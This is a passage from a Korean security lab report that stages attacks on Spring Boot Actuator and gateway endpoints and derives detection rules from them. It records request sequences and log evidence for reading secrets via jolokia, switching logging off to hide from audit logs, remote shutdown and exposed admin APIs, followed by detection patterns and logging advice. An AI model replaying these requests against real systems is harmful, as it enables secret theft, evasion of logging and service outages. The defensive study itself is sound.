- 이 상태의 health 본문에서 `readinessState` 와 `livenessState` 는 `UP` 이다. probe 경로를
  `/actuator/health` 전체 대신 `/actuator/health/readiness` 그룹으로 두면 pod 은 트래픽을 계속
  받는다. 다만 Eureka 에는 `DOWN` 으로 보여 다른 서비스의 호출은 실패한다. 근본 조치는 `refresh`
  와 `env` POST 를 외부에 열지 않는 것이다.

### 4.6 4단계: jolokia, loggers, shutdown

**jolokia(읽기).** 회원 서비스에만 있다. 애플리케이션 로그에는 남지 않는다.

```text
10.233.69.90 - - [03/Dec/2026:09:46:31 +0000] "GET /actuator/jolokia HTTP/1.1" 200 750 "SCANNER-UA" "-" 93 xff=10.233.69.79
10.233.69.90 - - [03/Dec/2026:09:46:31 +0000] "GET /actuator/jolokia/read/java.lang:type=Runtime/SystemProperties HTTP/1.1" 200 2445 "SCANNER-UA" "-" 7 xff=10.233.69.79
```

`read/java.lang:type=Runtime/SystemProperties` 의 응답에서 실행 옵션으로 넘긴 비밀값
(`-Dlab.secrets.api-key=…`)이 그대로 나왔다. `/actuator/env` 에서는 가려졌던 값이다.

**loggers(로그 끄기).** 6건을 1초 안에 보냈다. `POST /actuator/loggers/ROOT` 를 DEBUG, INFO, OFF
순으로 바꾸고 그 사이에 `GET /actuator/info` 로 확인했다.

| 순서 | 요청 | Tomcat access log | `AUDIT` |
|---|---|---|---|
| 1 | `POST /actuator/loggers/ROOT`(DEBUG, 28 B) | `204 -` | 남음(09:46:31.803) |
| 2 | `GET /actuator/info` | `200 253` | 남음. 이때 Tomcat 내부 DEBUG 줄이 폭발 |
| 3 | `POST /actuator/loggers/ROOT`(INFO, 27 B) | `204 -` | 남음(09:46:31.888) |
| 4 | `GET /actuator/info` | `200 253` | 남음 |
| 5 | `POST /actuator/loggers/ROOT`(OFF) | `204 -` | **없음** |
| 6 | `GET /actuator/info` | `200 253` | **없음** |

```text
10.233.69.90 - - [03/Dec/2026:09:46:31 +0000] "POST /actuator/loggers/ROOT HTTP/1.1" 204 - "SCANNER-UA" "-" 6 xff=10.233.69.79
2026-12-03 09:46:31.869 DEBUG 1 --- [io-8080-exec-10] o.apache.catalina.valves.RemoteIpValve : Incoming request /actuator/loggers/ROOT with originalRemoteAddr [10.233.69.…]
```

- 204 는 본문이 없어 `%b` 가 `-` 다.
- 로그를 끄는 요청은 애플리케이션 로그에서 자기를 지운다. 접속 로그에만 남는다.
- 흔적 두 가지: 평소 INFO 만 찍는 로그에 `org.apache.catalina` DEBUG 줄이 갑자기 나오는 것,
  접속 로그에는 있는데 감사 로그에 없는 요청이 생기는 것.

**shutdown.** `POST /actuator/shutdown` 은 200, 35바이트(`{"message":"Shutting down, bye..."}`)다.

```text
2026-12-03 09:46:31.954 INFO 1 --- [nio-8080-exec-4] AUDIT : remote=10.233.69.79 xff="-" method=POST uri="/actuator/shutdown" status=200 reqBytes=0 respBytes=35 ua="SCANNER-UA" ms=51
2026-12-03 09:46:32.459 INFO 1 --- [ Thread-2] o.apache.catalina.core.StandardService : Stopping service [Tomcat]
2026-12-03 09:46:32.481 INFO 1 --- [ Thread-2] com.netflix.discovery.DiscoveryClient : Shutting down DiscoveryClient ...
```

요청 스레드가 아닌 종료 스레드(`Thread-2`)가 Tomcat 을 정지시키고 컨테이너가 재시작된다.
pod 재시작 직전의 접속 로그에 `POST /actuator/shutdown 200` 이 있으면 사고다.

### 4.7 5단계: 내부 서비스 호출

게이트웨이의 서비스 ID 경로로 내부 서비스의 API 를 부른다. 19건, 0.2초. 애플리케이션 로그에는
남지 않는다.

| 요청 | 상태 | 비고 |
|---|---|---|
| `GET /module-svc-member/api/admin/members` | 200, 514 B | 인증 없는 관리자 API 가 게이트웨이 밖으로 노출 |
| `POST /module-svc-member/api/auth/login` | 200 | 합성 사용자 JWT 발급 |
| `GET /module-svc-member/api/members/2`, `/me` | 200 | |
| `GET /module-svc-order/actuator/env` 등 5건 | 404 | 없는 서비스 이름 추측 |

```text
2026-12-03 09:44:08.097 INFO 1 --- [or-http-epoll-2] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/module-svc-member/api/admin/members" status=200 reqBytes=- respBytes=514 ua="SCANNER-UA" ms=11
```

회원 서비스 접속 로그에는 `%h` 가 게이트웨이 pod IP(`10.233.69.90`), `xff=` 가 공격자 주소로 남고
감사 로그의 `remote=` 은 공격자 주소다. 내부 서비스 입장에서는 정상적인 게이트웨이 트래픽과
같은 모양이어서, 경로와 XFF 로만 구분된다.

### 4.8 운영 조치가 남긴 흔적(공격 아님)

랩 운영자가 7단계 뒤 회원 서비스를 재시작했다. 재시작 뒤 레지스트리에 옛 인스턴스가 남아 있는
동안 게이트웨이가 `Connection refused: /10.233.69.91:8080` 으로 500 을 여러 번 돌려줬다
(09:45:55–09:46:48, 6건). 이 500 들과 그 창의 `GET /module-svc-member/actuator/health` 는
공격이 아니라 운영 조치와 대기 확인이다. 4.4 의 5번(라우트 삭제)과 4.5 의 되돌리기 요청도
랩을 재사용하기 위한 운영 조치다. 실제 공격자는 되돌리지 않는다.

## 5. 탐지 규칙

접속 로그에서 볼 조건이다. 우선순위 순. 임계값은 이번 실행 수치에서 출발한 값이라 실제 트래픽으로
조정해야 한다.

| 우선 | 조건 | 근거 |
|---|---|---|
| 긴급 | `GET` `/actuator/heapdump`(서비스 ID 접두 포함) 응답 2xx, 응답 바이트 1 MB 초과. 1건이면 사고 | 3단계 200, 50.5 MB·53.2 MB. 탐색 단계에서도 4회 |
| 긴급 | `POST` 또는 `DELETE` `/actuator/gateway/routes/…` 응답 2xx | 4.4, 201 |
| 긴급 | `POST /actuator/gateway/refresh` 응답 2xx | 4.4, 200 4회 |
| 긴급 | `POST /actuator/env` 응답 2xx | 4.5, 회원 서비스 200 |
| 긴급 | `POST /actuator/refresh` 응답 2xx | 4.5, 200 0.6~3.2초 |
| 긴급 | `POST /actuator/shutdown` 응답 2xx | 4.6, 200 |
| 높음 | `POST /actuator/loggers/…` 응답 204 | 4.6, 3회 |
| 높음 | `GET /actuator/jolokia/(read\|write\|exec\|search)…` 응답 2xx | 4.6, 200 2,445 B |
| 높음 | 서비스 ID 접두 경로 `^/[a-z0-9-]+/(actuator\|v2/api-docs\|v3/api-docs\|swagger-ui\|swagger-resources\|api-docs\|api/admin)` 응답 2xx | 4.1, 4.7 |
| 높음 | `GET /actuator/(env\|gateway/routes\|mappings\|beans\|configprops\|threaddump\|loggers\|conditions)` 응답 2xx | 4.1, 4.2 |
| 중간 | 같은 클라이언트의 10초 창에서 서로 다른 경로 30개 이상 | 스크립트 41종, Nuclei 221종 |
| 중간 | 같은 클라이언트의 10초 창에서 요청 20건 이상이고 404 비율 50% 초과 | 61%, 61%, 95% |
| 중간 | `/actuator/…` 경로에 대한 405 | `GET /actuator/refresh` 405 = 엔드포인트 존재 |
| 중간 | `GET /actuator/info`, `(v2\|v3)/api-docs`, `/swagger-ui…`, `/swagger-resources` 응답 2xx | 4.1, 4.2 |

적용할 때 거둘 노이즈와 예외:

- kubelet readiness probe: 10초마다 `GET /actuator/health` 200, UA `kube-probe/1.36`. `health` 는
  규칙에서 빼고, UA 나 발신 주소(`10.233.69.1`)로 제외한다.
- 게이트웨이 앞의 로드밸런서 health check 도 같은 식으로 제외한다.
- 4.5 표의 `POST /actuator/refresh` 는 배포 자동화가 쓸 수 있다. 그 경우 발신 주소 허용 목록을
  둔다. 이 랩에는 정상 refresh 가 없다.

접속 로그 밖에서 볼 조건:

| 우선 | 소스 | 조건 | 근거 |
|---|---|---|---|
| 높음 | 애플리케이션 로그 | `Shutting down DiscoveryClient ...` 뒤에 `Setting initial instance status as: STARTING`, 요청 스레드에서 발생 | 4.5 |
| 높음 | 애플리케이션 로그 | `Request execution failure with status code 404; retrying on another server if available` 이 30초 간격 반복 | 4.5, 3회 |
| 높음 | 애플리케이션 로그 | `o.apache.catalina` DEBUG 줄이 INFO 만 찍던 서비스에 갑자기 나옴 | 4.6 |
| 높음 | 애플리케이션 로그 | `Stopping service [Tomcat]` 인데 직전 접속 로그에 `POST /actuator/shutdown 200` | 4.6 |
| 높음 | Eureka 서버 로그 | `Cancelled instance` 뒤 1초 안에 같은 인스턴스 `Registered` | 4.5 |
| 높음 | Eureka 서버 로그 | `Registered instance … with status DOWN` 뒤 UP 등록이 없음, 레지스트리에 `DOWN` 인스턴스가 남음 | 4.5, 게이트웨이 |
| 높음 | 애플리케이션 로그 | `Registering application … with status UP` 직후 복제 스레드(`nfoReplicator-0`)에 `Saw local status change event … current=DOWN, previous=UP` | 4.5, `DOWN` 이 된 2회 모두 |
| 높음 | 애플리케이션 로그 | `Ignoring onDemand update due to rate limiter` | 4.5, 위 줄과 함께 나옴 |
| 중간 | 네트워크 | 서비스 pod 에서 Eureka 서버가 아닌 곳으로 UA `Apache-HttpClient/… (Java/…)`, 경로 `/xstream/apps/`, 30초 주기 하트비트 | 4.5, 11건 |
| 중간 | 네트워크 | 서비스 pod 의 아웃바운드 50 MB 이상 전송 1회 | 4.3 |
| 중간 | Kubernetes | readiness probe 실패 이벤트와 pod `Ready=False`, 그런데 배포가 없었음 | 4.5 |

## 6. 로그를 남기는 방법

1. **접속 로그를 애플리케이션 로거와 분리한다.** 이 랩의 Tomcat access log 는 별도 Valve 라
   `ROOT` 로거를 꺼도 계속 기록됐다. 반면 감사 로그는 Slf4j 로거라 같이 꺼졌다. 감사 로그를
   애플리케이션 로거로 구현했다면 `loggers` 공격에 같이 사라진다.
2. **응답 바이트를 반드시 남긴다.** heapdump 탐지는 경로와 상태 코드만으로도 가능하지만,
   크기가 있어야 "응답을 받았다"와 "존재만 확인했다"가 구분된다. Content-Length 가 아니라
   실제 전송 바이트를 기록한다(청크 응답은 Content-Length 가 없다).
3. **TCP 피어 주소와 X-Forwarded-For 를 따로 남긴다.** 둘을 합치면 조작된 값을 진짜로 믿게 된다.
   게이트웨이 앞단에서 XFF 를 덮어쓰거나, 신뢰하는 프록시 주소에서 온 요청만 XFF 를 해석한다.
4. **User-Agent 를 남기되 판단 근거로 쓰지 않는다.** Reactor Netty 기본 access log 에는 UA 가
   없어서 감사 로그로 보완했다. UA 는 요청별로 바뀐다.
5. **밀리초 시각과 요청 ID 를 남긴다.** Netty access log 와 Tomcat `%t` 는 초 단위다. Tomcat 은
   기록을 몰아서 하니 `server.tomcat.accesslog.buffered=false` 를 검토한다.
6. **경로 전체를 그대로 남긴다.** 서비스 ID 접두(`/module-svc-member/actuator/env`)는 게이트웨이
   입장에서는 그냥 경로다. 접두를 걸러내고 기록하면 4.7 을 볼 수 없다.
7. **요청 본문 크기도 남긴다.** `POST /actuator/env` 의 `reqBytes=93`, 라우트 추가의 `reqBytes=423`
   처럼 메서드와 크기만으로 어떤 공격인지 가늠된다. 본문은 비밀값이 섞일 수 있으니 남기지 않는다.
8. **라우트 변경에는 애플리케이션 로그를 남긴다.** CVE-2022-22947 는 접속 로그만 남는다.
   `RouteDefinitionWriter` 에 변경 감사 로그를 넣으면 `POST`/`DELETE /actuator/gateway/routes` 와
   refresh 를 애플리케이션 로그에서도 볼 수 있다.

## 7. 한계

- 공격자가 클러스터 안의 pod 이다. 실제로는 로드밸런서나 Ingress 를 거치며 XFF 체인이 더 길고
  클라이언트 주소가 공인 IP 다. 주소 관련 결론(3.3 절)은 그대로 적용되지만 주소값은 다르다.
- 정상 트래픽이 없다. 임계값(경로 가지 수, 404 비율)은 이 랩의 공격 요청만으로 정한 값이라
  오탐률은 실제 트래픽에서 재조정해야 한다.
- Nuclei 의 OAST 기반 템플릿은 실행되지 않았다(클러스터에서 `oast.pro` 해석 불가).
  CVE-2022-22947 Nuclei 템플릿도 그래서 건너뛰었다. 이 CVE 는 4.4 의 스크립트로만 확인했다.
- 체인의 역직렬화 RCE 완결은 검증하지 않았다. 콜백 수신까지가 확인 범위다.
- 4.5 의 게이트웨이 `DOWN` 등록은 3회 중 2회 재현됐고 타이밍에 달려 있다. 첫 등록이 `DOWN` 으로
  나가게 한 health 지표는 찾지 못했다. 회원 서비스는 12-03 실행의 2회와 12-04 의 1회 모두 `UP` 으로
  돌아왔지만 표본이 작다. 되돌리기 성공 여부도 실행마다 다를 수 있다.
- Falco, eBPF 같은 런타임 탐지와 WAF 는 쓰지 않았다. 4.4 의 프로세스 실행과 4.3 의 아웃바운드
  50 MB 는 접속 로그가 아닌 쪽에서 보면 더 빨리 보일 수 있다.
- 원본 문서의 "노출정보 및 위험도별 조치" 표는 그대로 유효하다. 이 문서는 탐지 쪽을 채운 것이다.

## 부록: 증거 파일

| 파일 | 내용 |
|---|---|
| `evidence/stage_summary.md` | 단계별 요약(요청 수·상태 코드·바이트·경로 목록·애플리케이션 로그 흔적) |
| `evidence/timeline.csv` | 접속 로그와 감사 로그를 한 줄로 합치고 단계를 붙인 타임라인 |
| `evidence/logs/pre-reset/`, `evidence/logs/final/` | 서버 로그 원문(7단계 직전, 실행 끝) |
| `evidence/attacker/requests.csv` | 공격자가 보낸 요청 기록(메서드·경로·상태·바이트·소요 시간) |
| `evidence/attacker/*.json` | 단계별 공격 결과(heapdump 추출값, RCE 확인, 콜백 기록 등) |
| `evidence/attacker/nuclei/` | Nuclei 실행 로그와 매칭 결과 |
| `evidence/post-run-gateway-down/` | 4.5 의 게이트웨이 `DOWN` 상태 증거(12-03 실행) |
| `evidence/refresh-experiment/` | 4.5 의 재현 실험 기록(12-04, 게이트웨이 2회·회원 서비스 1회) |
| `evidence/validation-run/README.md` | 검증 실행에서만 본 로그(공격자 서버 소멸 뒤의 주소 포함 스택 트레이스) |
